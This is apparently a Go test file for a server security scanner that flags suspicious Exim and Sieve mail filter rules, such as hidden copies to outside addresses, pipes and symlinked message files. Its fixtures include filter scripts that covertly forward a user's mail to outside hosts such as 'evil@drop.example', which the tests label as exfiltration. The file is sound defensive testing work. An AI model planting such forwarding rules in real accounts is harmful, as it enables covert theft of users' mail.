package checks

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/pidginhost/csm/internal/alert"
)

func TestMailFilterTemplateCorrelation(t *testing.T) {
	for _, tc := range []struct {
		name, alice, bob string
		shared           bool
	}{
		{"different recipients", "$local_part@partner.example", "$local_part@partner.example", false},
		{"same recipient", "${local_part}@partner.example", "alice@partner.example", true},
		{"folded display name", `"Team\nList <staff@partner.example>"`, "staff@partner.example", true},
		{"same domain", "archive@$domain.partner.example", "archive@example.com.partner.example", true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var all []mailFilterPending
			for user, dest := range map[string]string{"alice": tc.alice, "bob": tc.bob} {
				mb := filterMailbox{localPart: user, domain: "example.com"}
				rules := mustParseEximFilter(t, "unseen deliver "+dest)
				all = append(all, mailFilterPendings("/f/"+user, mb, rules, nil, nil, false, mailFilterMechanismExim)...)
			}
			applyMailFilterCorroboration(all)
			want := alert.Warning
			if tc.shared {
				want = alert.Critical
			}
			if len(all) != 2 {
				t.Fatalf("got %d findings, want two", len(all))
			}
			for _, p := range all {
				if p.finding.Severity != want || strings.Contains(p.finding.Details, "Cross-account") != tc.shared ||
					strings.Contains(p.finding.Details, "Team\nList") {
					t.Errorf("shared = %v, got %+v", tc.shared, p.finding)
				}
			}
		})
	}
}

func TestMailFilterTemplateSieveRecipient(t *testing.T) {
	mb := filterMailbox{localPart: "bob", domain: "example.com"}
	rules, err := parseSieveFilter(`require ["copy", "variables"]; set "name" "staff"; redirect :copy "${name}@partner.example";`)
	if err != nil {
		t.Fatal(err)
	}
	got := mailFilterPendings("/f", mb, rules, nil, nil, false, mailFilterMechanismSieve)
	applyMailFilterCorroboration(got)
	if len(got) != 1 || got[0].dest != "" || got[0].finding.Severity != alert.Critical || !strings.Contains(got[0].finding.Message, "only known at delivery") {
		t.Fatalf("computed recipient treated as a fixed address: %+v", got)
	}
}

func TestMailFilterListIgnoresEmptyItems(t *testing.T) {
	rules, err := parseEximFilterFile("\n  \n, ,\nalice@partner.example, ,\n")
	if err != nil || len(rules) != 1 || len(rules[0].actions) != 1 || rules[0].actions[0].arg != "alice@partner.example" {
		t.Fatalf("rules = %+v, err = %v", rules, err)
	}
}

func TestMailFilterSizeIncludesWholeFile(t *testing.T) {
	for _, tag := range []string{"# Exim filter\n", "# Sieve filter\n", ""} {
		_, err := parseEximFilterFile(tag + "\x00" + strings.Repeat(" ", maxFilterScriptBytes))
		if !errors.Is(err, errAccountFileTooLarge) {
			t.Errorf("%q: got %v, want oversized file", tag, err)
		}
	}
}

func TestMailFilterKnownCopyRequiresRetention(t *testing.T) {
	mb := filterMailbox{localPart: "bob", domain: "example.com"}
	known := []string{"bob@example.com: team@partner.example"}
	for _, other := range []string{`redirect "sales@example.com";`, `if true { redirect "sales@example.com"; }`} {
		got := scoreSieve(t, `redirect :copy "team@partner.example"; `+other, mb, nil, known)
		if len(got) != 1 || got[0].kind != "exfil" || got[0].retainsLocalCopy {
			t.Errorf("%s: expected one forward with no retained copy, got %+v", other, got)
		}
	}
}

func TestMailFilterEarlierCopySurvivesStop(t *testing.T) {
	const test = "if $h_subject: contains order then "
	const save = "save $home/mail/example.com/bob/ "
	script := test + save + "endif " + test + "deliver evil@drop.example " +
		"if $h_to: contains sales then finish endif " + save + "endif"
	if got := judgedCopy(t, mustParseEximFilter(t, script), script); got == copyLost {
		t.Fatal("a later finish cannot cancel the copy already filed")
	}
}

func TestMailFilterHeaderChangeEndsCopyProof(t *testing.T) {
	const test = `if header :is "X-List" "team" { `
	script := `require "editheader"; ` + test + `redirect "team@partner.example"; } deleteheader "X-List"; ` + test + `keep; }`
	got := scoreSieve(t, script, filterMailbox{localPart: "bob", domain: "example.com"}, nil, nil)
	if len(got) != 1 || got[0].kind != "forwarder" || !got[0].onlyIfNew {
		t.Fatalf("a test on a removed header proved a copy: %+v", got)
	}
}

func TestValiasQuotedCommasDoNotConsumeDestinationBudget(t *testing.T) {
	dest := `"|/home/u/mail ` + strings.Repeat(",", 45000) + `"`
	entries, err := ParseValiasEntries(strings.NewReader("bob: "+dest+"\nalice: team@partner.example\n"), "example.com")
	if err != nil || len(entries) != 2 || entries[0].Dest != strings.Trim(dest, `"`) || entries[1].Dest != "team@partner.example" {
		t.Fatalf("got %d entries, err = %v, want a single pipe and a forward", len(entries), err)
	}
}

func TestMailFilterMessageFileStaysUnderHome(t *testing.T) {
	withMockOS(t, realOS{})
	home, outside := t.TempDir(), t.TempDir()
	mb := filterMailbox{home: home, localPart: "bob", domain: "example.com"}
	for _, dir := range []string{home, outside} {
		if err := os.WriteFile(filepath.Join(dir, "reply"), []byte("Away"), 0600); err != nil {
			t.Fatal(err)
		}
	}
	for link, target := range map[string]string{
		"local":     "reply",
		"absolute":  filepath.Join(home, "reply"),
		"elsewhere": filepath.Join(outside, "reply"),
		"other":     outside,
	} {
		if err := os.Symlink(target, filepath.Join(home, link)); err != nil {
			t.Fatal(err)
		}
	}
	for path, report := range map[string]bool{
		"reply": false, "local": false, "absolute": false, "missing": false,
		"elsewhere": true, "other/reply": true,
	} {
		rules := mustParseEximFilter(t, "vacation expand file $home/"+path)
		dropHarmlessMessageFiles(rules, mb)
		got := scoreFilterRules(rules, mb, nil, nil)
		if report && (len(got) != 1 || got[0].kind != "pipe") || !report && len(got) != 0 {
			t.Errorf("%s: report = %v, got %+v", path, report, got)
		}
	}
}

func TestMailFilterMessageFileReadOncePerFilter(t *testing.T) {
	reads := 0
	withMockOS(t, &mockOS{readFile: func(path string) ([]byte, error) {
		reads++
		return []byte("Away"), nil
	}})
	mb := filterMailbox{home: "/home/u", localPart: "bob", domain: "example.com"}
	rules := mustParseEximFilter(t, "vacation vacation expand file /home/u/.vacation.msg")
	dropHarmlessMessageFiles(rules, mb)
	if got := scoreFilterRules(rules, mb, nil, nil); len(got) != 0 || reads != 1 {
		t.Errorf("got %d reads and %+v, want one read and no findings", reads, got)
	}
}

func TestMailFilterMessageFileWorkBound(t *testing.T) {
	data := make([]byte, accountFileMaxBytes/2+1)
	reads := 0
	withMockOS(t, &mockOS{readFile: func(path string) ([]byte, error) {
		reads++
		return data, nil
	}})
	mb := filterMailbox{home: "/home/u", localPart: "bob", domain: "example.com"}
	rules := mustParseEximFilter(t, "vacation expand file $home/one vacation expand file $home/two vacation expand file $home/three")
	dropHarmlessMessageFiles(rules, mb)
	got := scoreFilterRules(rules, mb, nil, nil)
	if reads != 2 || len(got) != 2 || got[0].dest != "$home/two" || got[1].dest != "$home/three" {
		t.Errorf("got %d reads and %+v, want the two unchecked files reported", reads, got)
	}
}
